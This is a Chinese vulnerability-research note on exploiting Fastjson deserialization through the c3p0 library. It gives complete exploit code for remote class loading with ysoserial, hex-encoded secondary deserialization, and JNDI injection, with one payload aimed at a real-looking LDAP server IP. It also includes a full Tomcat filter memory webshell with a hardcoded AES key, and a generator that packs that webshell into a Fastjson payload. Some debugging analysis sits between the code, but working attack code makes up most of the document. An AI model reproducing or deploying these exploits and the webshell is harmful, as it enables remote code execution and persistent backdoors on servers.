---
title: "FastJson c3p0利用"
slug: gcgha0yhre5k82sl
doc_id: 265286991
category: "漏洞研究"
path: "漏洞研究 / 组件 / FastJason"
created: 2026-04-11 06:39
updated: 2026-04-12 03:59
words: 19480
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/gcgha0yhre5k82sl
---
c3p0主要是用于fastjson的回显上



利用方式还是借助yso的payload，先将yso打包成jar包，然后导入到我们自己项目的libraries中



# http base
## 漏洞复现
exp

```java
package moon5.fun.c3p0;

import ysoserial.payloads.C3P0;
import ysoserial.Serializer;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.util.Base64;

public class C3P0Test {
    public static void main(String[] args) throws Exception{
        C3P0 c3P0 = new C3P0();
        Object obj = c3P0.getObject("http://x.x.x.x:1234/:Rce");
        String payload = serialize(obj);
        unSerialize(payload);

    }

    private static String serialize(Object obj) throws Exception {
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        ObjectOutputStream os = new ObjectOutputStream(bos);
        os.writeObject(obj);
        os.flush();
        os.close();
        return Base64.getEncoder().encodeToString(bos.toByteArray());
    }

    private static void unSerialize(String payload) throws Exception {
        ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(payload)));
        ois.readObject();
    }

}

```

起一个http服务器，将Rce.class放上去

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775891502025-f7283b09-e00a-42d7-9ddd-b8f986ffc44c.png)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775891547534-93552d8f-de50-4116-be68-e61ff7af8d04.png)



## 漏洞分析
我们先来看一下yso的C3P0链

```java
package ysoserial.payloads;


import java.io.PrintWriter;
import java.sql.SQLException;
import java.sql.SQLFeatureNotSupportedException;
import java.util.logging.Logger;

import javax.naming.NamingException;
import javax.naming.Reference;
import javax.naming.Referenceable;
import javax.sql.ConnectionPoolDataSource;
import javax.sql.PooledConnection;

import com.mchange.v2.c3p0.PoolBackedDataSource;
import com.mchange.v2.c3p0.impl.PoolBackedDataSourceBase;

import ysoserial.payloads.annotation.Authors;
import ysoserial.payloads.annotation.Dependencies;
import ysoserial.payloads.annotation.PayloadTest;
import ysoserial.payloads.util.PayloadRunner;
import ysoserial.payloads.util.Reflections;


/**
 *
 *
 * com.sun.jndi.rmi.registry.RegistryContext->lookup
 * com.mchange.v2.naming.ReferenceIndirector$ReferenceSerialized->getObject
 * com.mchange.v2.c3p0.impl.PoolBackedDataSourceBase->readObject
 *
 * Arguments:
 * - base_url:classname
 *
 * Yields:
 * - Instantiation of remotely loaded class
 *
 * @author mbechler
 *
 */
@PayloadTest ( harness="ysoserial.test.payloads.RemoteClassLoadingTest" )
@Dependencies( { "com.mchange:c3p0:0.9.5.2" ,"com.mchange:mchange-commons-java:0.2.11"} )
@Authors({ Authors.MBECHLER })
public class C3P0 implements ObjectPayload<Object> {
    public Object getObject ( String command ) throws Exception {
        int sep = command.lastIndexOf(':');
        if ( sep < 0 ) {
            throw new IllegalArgumentException("Command format is: <base_url>:<classname>");
        }

        String url = command.substring(0, sep);
        String className = command.substring(sep + 1);

        PoolBackedDataSource b = Reflections.createWithoutConstructor(PoolBackedDataSource.class);
        Reflections.getField(PoolBackedDataSourceBase.class, "connectionPoolDataSource").set(b, new PoolSource(className, url));
        return b;
    }




    private static final class PoolSource implements ConnectionPoolDataSource, Referenceable {

        private String className;
        private String url;

        public PoolSource ( String className, String url ) {
            this.className = className;
            this.url = url;
        }

        public Reference getReference () throws NamingException {
            return new Reference("exploit", this.className, this.url);
        }

        public PrintWriter getLogWriter () throws SQLException {return null;}
        public void setLogWriter ( PrintWriter out ) throws SQLException {}
        public void setLoginTimeout ( int seconds ) throws SQLException {}
        public int getLoginTimeout () throws SQLException {return 0;}
        public Logger getParentLogger () throws SQLFeatureNotSupportedException {return null;}
        public PooledConnection getPooledConnection () throws SQLException {return null;}
        public PooledConnection getPooledConnection ( String user, String password ) throws SQLException {return null;}

    }


    public static void main ( final String[] args ) throws Exception {
        PayloadRunner.run(C3P0.class, args);
    }

}

```

<font style="color:rgb(80, 80, 80);">我们看到getObject()方法，他就是通过</font>`<font style="color:rgb(102, 102, 102);background-color:rgb(238, 238, 238);">:</font>`<font style="color:rgb(80, 80, 80);">截断，获取url和类名，然后反射创建</font>`<font style="color:rgb(102, 102, 102);background-color:rgb(238, 238, 238);">PoolBackedDataSource</font>`<font style="color:rgb(80, 80, 80);">类，设置其</font>`<font style="color:rgb(102, 102, 102);background-color:rgb(238, 238, 238);">connectionPoolDataSource</font>`<font style="color:rgb(80, 80, 80);">属性设置为</font>`<font style="color:rgb(102, 102, 102);background-color:rgb(238, 238, 238);">new PoolSource(className, url)</font>`<font style="color:rgb(80, 80, 80);">实例。</font>

<font style="color:rgb(80, 80, 80);">PoolSource通过创建一个Reference来传入我们的url和类名</font>

---

接下来我们进行调试分析先在序列化处打断点

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775892400247-3510eeec-937a-4070-b70e-258cc71a7176.png)

进入到PoolBackedDataSourceBase中

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775892448497-da92b03f-9f1f-4a59-a41c-79ff8947e4da.png)

首先会对<font style="color:#080808;background-color:#ffffff;">this.connectionPoolDataSource进行序列化，但由于我们输入的是PollSource无法进行序列化所以会进行</font>![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775892554218-a7700249-95d9-47f6-abf3-f79f04f3f356.png)

此处会对<font style="color:#080808;background-color:#ffffff;">indirector.indirectForm(this.connectionPoolDataSource)进行序列化</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775892589314-219ae0d5-7f58-4b51-b8e7-66e716ac85ee.png)

跟进indrectForm方法

此处会调用PoolSource的getReference方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775892679193-784f0d12-89f0-4c4c-a948-8b9949493efe.png)

继续跟进实例化<font style="color:#080808;background-color:#ffffff;">ReferenceSerialized</font>

<font style="color:#080808;background-color:#ffffff;">此处会将我们构造的恶意Reference赋值给var1</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775892808510-a56b5be8-6a9f-4b2f-b07d-1e8c2c835730.png)

序列化分析完成后我们接下来继续分析反序列化

在<font style="color:#080808;background-color:#ffffff;">PoolBackedDataSourceBase的readObject方法上下个断点</font>

<font style="color:#080808;background-color:#ffffff;">首先会判断序列化出来的o是不是IndirectlySerialized</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775893059887-022826e7-2f94-4b38-9dd9-849f869e56e7.png)

触发getObject方法，跟进

此处会将我们的恶意reference转换成Object

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775893151303-233aafd8-79af-4b97-8794-94869e4a7d3a.png)

跟进

获取恶意类名和地址分别存入var4和var11

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775893240548-aed42dc2-140d-4276-8274-ed8a7a530a98.png)通过URLClassLoader获取恶意类

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775893339821-d33b7e88-100c-4e4a-b096-516ea8514cc0.png)

最终Class.forName会触发我们的恶意类，<font style="color:rgb(80, 80, 80);">如果</font>`<font style="color:rgb(102, 102, 102);background-color:rgb(238, 238, 238);">initalize</font>`<font style="color:rgb(80, 80, 80);">这个参数传了 true，那么给定的类如果之前没有被初始化过，那么会被初始化，造成远程代码执行</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775893433509-23a4fe3e-b883-490a-91f4-576fa12e35b9.png)



# hex二次反序列化
<font style="color:rgb(80, 80, 80);">这个可以满足fastjson和c3p0可以做到不出网利用。首先生成序列化payload，这里的payload注意是需要本地的另一条Gadget比如CC或者CB链，然后hex编码一下拼到PoC里</font>

## 漏洞复现
**依赖**

```java
        <dependency>
            <groupId>com.mchange</groupId>
            <artifactId>c3p0</artifactId>
            <version>0.9.5.2</version>
        </dependency>
        <dependency>
            <groupId>com.alibaba</groupId>
            <artifactId>fastjson</artifactId>
            <version>1.2.47</version>
        </dependency>
        <dependency>
            <groupId>commons-collections</groupId>
            <artifactId>commons-collections</artifactId>
            <version>3.2.1</version>
        </dependency>
```

先利用yso生成一条gadget链，cc链、cb链都可以，然后进行hex编码

```java
java -jar ysoserial-all.jar CommonsCollections1 Calc
```

**payload**

```java
{
  "a": {
    "@type": "java.lang.Class",
    "val": "com.mchange.v2.c3p0.WrapperConnectionPoolDataSource"
  },
  "b": {
    "@type": "com.mchange.v2.c3p0.WrapperConnectionPoolDataSource",
    "userOverridesAsString":"HexAsciiSerializedMap:hex编码内容;"
  }
}
```

**exp**

```java
package moon5.fun;

import com.alibaba.fastjson.JSON;

import javax.xml.bind.DatatypeConverter;
import java.util.Base64;
import java.util.Scanner;

public class HexBypass {
    public static void main(String[] args) {
        Scanner scanner = new Scanner(System.in);
        String base = scanner.next();
        byte[] bytes = Base64.getDecoder().decode(base);
        String hex = DatatypeConverter.printHexBinary(bytes);

        String payload = String.format("{\n" +
                "  \"a\": {\n" +
                "    \"@type\": \"java.lang.Class\",\n" +
                "    \"val\": \"com.mchange.v2.c3p0.WrapperConnectionPoolDataSource\"\n" +
                "  },\n" +
                "  \"b\": {\n" +
                "    \"@type\": \"com.mchange.v2.c3p0.WrapperConnectionPoolDataSource\",\n" +
                "    \"userOverridesAsString\":\"HexAsciiSerializedMap:%s;\"\n" +
                "  }\n" +
                "}", hex);

        JSON.parse(payload);
    }
}

```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775897393156-ce36df43-4a8e-4022-87ad-5a1669599d18.png)

## 漏洞分析
Fastjson会自动调用@type类中符合要求的setter和getter方法



我们在<font style="color:#080808;background-color:#ffffff;">WrapperConnectionPoolDataSource的setUpPropertyListeners方法上下一个断点</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775897655847-02db960f-b58b-4f74-a4f4-0a8e20700e94.png)

会调用<font style="color:#080808;background-color:#ffffff;">parseUserOverridesAsString将我们传入的hex字符串解密成byte数组</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775897795320-e87ba645-adf0-4f5b-949c-0f88bc9bbcfc.png)

跟进fromByteArray方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775897872808-950c6f0c-55f6-4254-8aa9-522d5cb6e4fc.png)

跟进deserializeFromByteArray方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775897895254-15710c5c-b60b-4b73-af38-cf1737fa302f.png)

此处会将我们的gadget链进行反序列化，触发恶意代码执行

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775897923837-ec4e9ba7-bbf4-41dd-9cfc-130819efc66b.png)



## 打Fastjson 内存马
<font style="color:rgb(31, 35, 40);">FastJson全版本都存在原生反序列化漏洞，且是通过TemplatesImpl加载类，很适合打内存马。</font>

```java
import com.sun.org.apache.xalan.internal.xsltc.DOM;
import com.sun.org.apache.xalan.internal.xsltc.TransletException;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xml.internal.dtm.DTMAxisIterator;
import com.sun.org.apache.xml.internal.serializer.SerializationHandler;
import org.apache.catalina.Context;
import org.apache.catalina.core.ApplicationFilterConfig;
import org.apache.catalina.core.StandardContext;
import org.apache.catalina.loader.WebappClassLoaderBase;
import org.apache.tomcat.util.descriptor.web.FilterDef;
import org.apache.tomcat.util.descriptor.web.FilterMap;

import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;
import javax.servlet.*;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import javax.servlet.http.HttpSession;
import java.io.IOException;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.util.HashMap;
import java.util.Map;
// 冰蝎的密码为：goautomne
public class RcememShell extends AbstractTranslet implements Filter{
    private final String pa = "3ad2fddfe8bad8e6";

    static{
        try{
            final String name = "AutomneGreet";
            WebappClassLoaderBase webappClassLoaderBase = (WebappClassLoaderBase) Thread.currentThread().getContextClassLoader();
            StandardContext standardContext = (StandardContext) webappClassLoaderBase.getResources().getContext();

            Field Configs = Class.forName("org.apache.catalina.core.StandardContext").getDeclaredField("filterConfigs");
            Configs.setAccessible(true);
            Map filterConfigs = (Map) Configs.get(standardContext);

            if (filterConfigs.get(name) == null){
                Filter filter = new RcememShell();

                FilterDef filterDef = new FilterDef();
                filterDef.setFilter(filter);
                filterDef.setFilterName(name);
                filterDef.setFilterClass(filter.getClass().getName());

                standardContext.addFilterDef(filterDef);

                FilterMap filterMap = new FilterMap();
                filterMap.addURLPattern("/*");
                filterMap.setFilterName(name);
                filterMap.setDispatcher(DispatcherType.REQUEST.name());

                standardContext.addFilterMapBefore(filterMap);

                Constructor constructor = ApplicationFilterConfig.class.getDeclaredConstructor(Context.class,FilterDef.class);
                constructor.setAccessible(true);
                ApplicationFilterConfig filterConfig = (ApplicationFilterConfig) constructor.newInstance(standardContext,filterDef);

                filterConfigs.put(name,filterConfig);
            }
        }catch (Exception hi){
            //hi.printStackTrace();
        }
    }

    @Override
    public void init(FilterConfig filterConfig) throws ServletException {

    }

    @Override
    public void doFilter(ServletRequest servletRequest, ServletResponse servletResponse, FilterChain filterChain) throws IOException, ServletException {
        HttpServletRequest request = (HttpServletRequest) servletRequest;
        HttpServletResponse response = (HttpServletResponse) servletResponse;
        HttpSession session = request.getSession();

        Map<String, Object> pageContext = new HashMap<String, Object>();
        pageContext.put("session", session);
        pageContext.put("request", request);
        pageContext.put("response", response);

        ClassLoader cl = (ClassLoader) Thread.currentThread().getContextClassLoader();

        if (request.getMethod().equals("POST")) {
            if (cl.getClass().getSuperclass().getName().equals("java.lang.ClassLoader")) {
                Class Lclass = cl.getClass().getSuperclass();
                RushThere(Lclass, cl, session, request, pageContext);
            } else if (cl.getClass().getSuperclass().getSuperclass().getName().equals("java.lang.ClassLoader")) {
                Class Lclass = cl.getClass().getSuperclass().getSuperclass();
                RushThere(Lclass, cl, session, request, pageContext);
            } else if (cl.getClass().getSuperclass().getSuperclass().getSuperclass().getName().equals("java.lang.ClassLoader")) {
                Class Lclass = cl.getClass().getSuperclass().getSuperclass().getSuperclass();
                RushThere(Lclass, cl, session, request, pageContext);
            } else if (cl.getClass().getSuperclass().getSuperclass().getSuperclass().getSuperclass().getName().equals("java.lang.ClassLoader")) {
                Class Lclass = cl.getClass().getSuperclass().getSuperclass().getSuperclass().getSuperclass();
                RushThere(Lclass, cl, session, request, pageContext);
            } else if (cl.getClass().getSuperclass().getSuperclass().getSuperclass().getSuperclass().getSuperclass().getName().equals("java.lang.ClassLoader")) {
                Class Lclass = cl.getClass().getSuperclass().getSuperclass().getSuperclass().getSuperclass().getSuperclass();
                RushThere(Lclass, cl, session, request, pageContext);
            } else {
                Class Lclass = cl.getClass().getSuperclass().getSuperclass().getSuperclass().getSuperclass().getSuperclass().getSuperclass();
                RushThere(Lclass, cl, session, request, pageContext);
            }
            filterChain.doFilter(servletRequest, servletResponse);
        }
    }

    @Override
    public void destroy() {

    }

    public void RushThere(Class Lclass, ClassLoader cl, HttpSession session, HttpServletRequest request,Map<String, Object> pageContext){
        byte[] bytecode = java.util.Base64.getDecoder().decode("yv66vgAAADQAGgoABAAUCgAEABUHABYHABcBAAY8aW5pdD4BABooTGphdmEvbGFuZy9DbGFzc0xvYWRlcjspVgEABENvZGUBAA9MaW5lTnVtYmVyVGFibGUBABJMb2NhbFZhcmlhYmxlVGFibGUBAAR0aGlzAQADTFU7AQABYwEAF0xqYXZhL2xhbmcvQ2xhc3NMb2FkZXI7AQABZwEAFShbQilMamF2YS9sYW5nL0NsYXNzOwEAAWIBAAJbQgEAClNvdXJjZUZpbGUBAAZVLmphdmEMAAUABgwAGAAZAQABVQEAFWphdmEvbGFuZy9DbGFzc0xvYWRlcgEAC2RlZmluZUNsYXNzAQAXKFtCSUkpTGphdmEvbGFuZy9DbGFzczsAIQADAAQAAAAAAAIAAAAFAAYAAQAHAAAAOgACAAIAAAAGKiu3AAGxAAAAAgAIAAAABgABAAAAAgAJAAAAFgACAAAABgAKAAsAAAAAAAYADAANAAEAAQAOAA8AAQAHAAAAPQAEAAIAAAAJKisDK763AAKwAAAAAgAIAAAABgABAAAAAwAJAAAAFgACAAAACQAKAAsAAAAAAAkAEAARAAEAAQASAAAAAgAT");
        try {
            java.lang.reflect.Method define = Lclass.getDeclaredMethod("defineClass", byte[].class, int.class, int.class);
            define.setAccessible(true);
            Class uclass = null;
            try {
                uclass = cl.loadClass("U");
            } catch (ClassNotFoundException e) {
                uclass = (Class) define.invoke(cl, bytecode, 0, bytecode.length);
            }
            Constructor constructor = uclass.getDeclaredConstructor(ClassLoader.class);
            constructor.setAccessible(true);
            Object u = constructor.newInstance(this.getClass().getClassLoader());
            Method Um = uclass.getDeclaredMethod("g", byte[].class);
            Um.setAccessible(true);
            String k = pa;
            session.setAttribute("u", k);
            Cipher c = Cipher.getInstance("AES");
            c.init(2, new SecretKeySpec(k.getBytes(), "AES"));
            byte[] eClassBytes = c.doFinal(new sun.misc.BASE64Decoder().decodeBuffer(request.getReader().readLine()));
            Class eclass = (Class) Um.invoke(u, eClassBytes);
            Object a = eclass.newInstance();
            Method b = eclass.getDeclaredMethod("equals", Object.class);
            b.setAccessible(true);
            b.invoke(a, pageContext);
            return;
        }catch (Exception ig){
            //ig.printStackTrace();
        }
    }

    @Override
    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {

    }

    @Override
    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) throws TransletException {

    }
}

```

将内存马编译成class文件

```java
package moon5.fun;

import com.alibaba.fastjson.JSONArray;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;

import javax.management.BadAttributeValueExpException;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.HashMap;

public class HexMemoryBypass {
    public static void main(String[] args) throws Exception {
        String hex2 = bytesToHex(tobyteArray(getMemory()));
        String FJ1247 = "{\n" +
                "    \"a\":{\n" +
                "        \"@type\":\"java.lang.Class\",\n" +
                "        \"val\":\"com.mchange.v2.c3p0.WrapperConnectionPoolDataSource\"\n" +
                "    },\n" +
                "    \"b\":{\n" +
                "        \"@type\":\"com.mchange.v2.c3p0.WrapperConnectionPoolDataSource\",\n" +
                "        \"userOverridesAsString\":\"HexAsciiSerializedMap:" + hex2 + ";\",\n" +
                "    }\n" +
                "}\n";
        System.out.println(FJ1247);
    }

    //利用TemplatesImpl加载内存马字节码
    private static Object getMemory() throws Exception {
        TemplatesImpl templates = TemplatesImpl.class.newInstance();
        byte[] bytes = Files.readAllBytes(Paths.get("F:\\JavaLearing\\class\\IceShell.class"));
        setValue(templates, "_name", "1");
        setValue(templates, "_tfactory", null);
        setValue(templates, "_bytecodes", new byte[][]{bytes});

        JSONArray jsonArray = new JSONArray();
        jsonArray.add(templates);

        BadAttributeValueExpException bd = new BadAttributeValueExpException(null);
        setValue(bd, "val", jsonArray);

        HashMap<Object, Object> hashMap = new HashMap<>();
        hashMap.put(templates, bd);
        return hashMap;

    }

    private static void setValue(Object obj, String fieldName, Object value) throws Exception {
        Class<?> clazz = obj.getClass();
        Field field = clazz.getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }

    //将类序列化为字节数组
    public static byte[] tobyteArray(Object o) throws IOException {
        ByteArrayOutputStream bao = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(bao);
        oos.writeObject(o);   //
        return bao.toByteArray();
    }

    //字节数组转十六进制
    public static String bytesToHex(byte[] bytes) {
        StringBuffer stringBuffer = new StringBuffer();
        for (int i = 0; i < bytes.length; i++) {
            String hex = Integer.toHexString(bytes[i] & 0xff);      //bytes[]中为带符号字节-255~+255，&0xff: 保证得到的数据在0~255之间
            if (hex.length()<2){
                stringBuffer.append("0" + hex);   //0-9 则在前面加‘0’,保证2位避免后面读取错误
            }else {
                stringBuffer.append(hex);
            }
        }
        return stringBuffer.toString();
    }

}

```



# jndi 利用
<font style="color:rgb(80, 80, 80);">此方法可以配合tomcatEcho，达到回显</font>

## <font style="color:rgb(80, 80, 80);">漏洞复现</font>
```java
{
  "@type": "com.mchange.v2.c3p0.JndiRefForwardingDataSource",
  "jndiName": "ldap://127.0.0.1:1389/Exp",
  "loginTimeout": 0
}
```

```java
package moon5.fun;

import com.alibaba.fastjson.JSON;

public class JndiBypass {
    public static void main(String[] args) {
        String payload = "{\n" +
                "  \"@type\": \"com.mchange.v2.c3p0.JndiRefForwardingDataSource\",\n" +
                "  \"jndiName\": \"ldap://211.154.17.178:1389/qw4We\",\n" +
                "  \"loginTimeout\": 0\n" +
                "}";

        JSON.parse(payload);
    }
}

```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775898627780-93c8ffc5-aed0-445a-8a3c-ad6c11ce95f9.png)

## 漏洞分析
fastjson会先去调用`<font style="color:rgb(102, 102, 102);background-color:rgb(238, 238, 238);">com.mchange.v2.c3p0.JndiRefForwardingDataSource</font>`<font style="color:rgb(80, 80, 80);">的</font>`<font style="color:rgb(102, 102, 102);background-color:rgb(238, 238, 238);">setJndiName</font>`<font style="color:rgb(80, 80, 80);">,但是由于该类没有该方法就会调用其父类</font>`<font style="color:rgb(102, 102, 102);background-color:rgb(238, 238, 238);">com.mchange.v2.c3p0.impl.JndiRefDataSourceBase</font>`<font style="color:rgb(80, 80, 80);">的</font>`<font style="color:rgb(102, 102, 102);background-color:rgb(238, 238, 238);">setJndiName</font>`<font style="color:rgb(80, 80, 80);">。</font>

<font style="color:rgb(80, 80, 80);">此处传入了我们的恶意jndi服务地址</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775898752521-641fafae-6c8c-407f-8d26-6eca708d1e5f.png)

之后自动调用setloginTimeout方法，跟进inner方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775898851390-20a57be9-997e-4113-9ac3-6ea0ae1c20e3.png)

跟进dereference方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775898876292-9ba5963a-5de5-4d19-ae5a-9f8493476cd3.png)

此处会调用lookup方法触发jndi注入

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775898928627-2bd66a89-5005-4183-b611-057cd4ae8138.png)
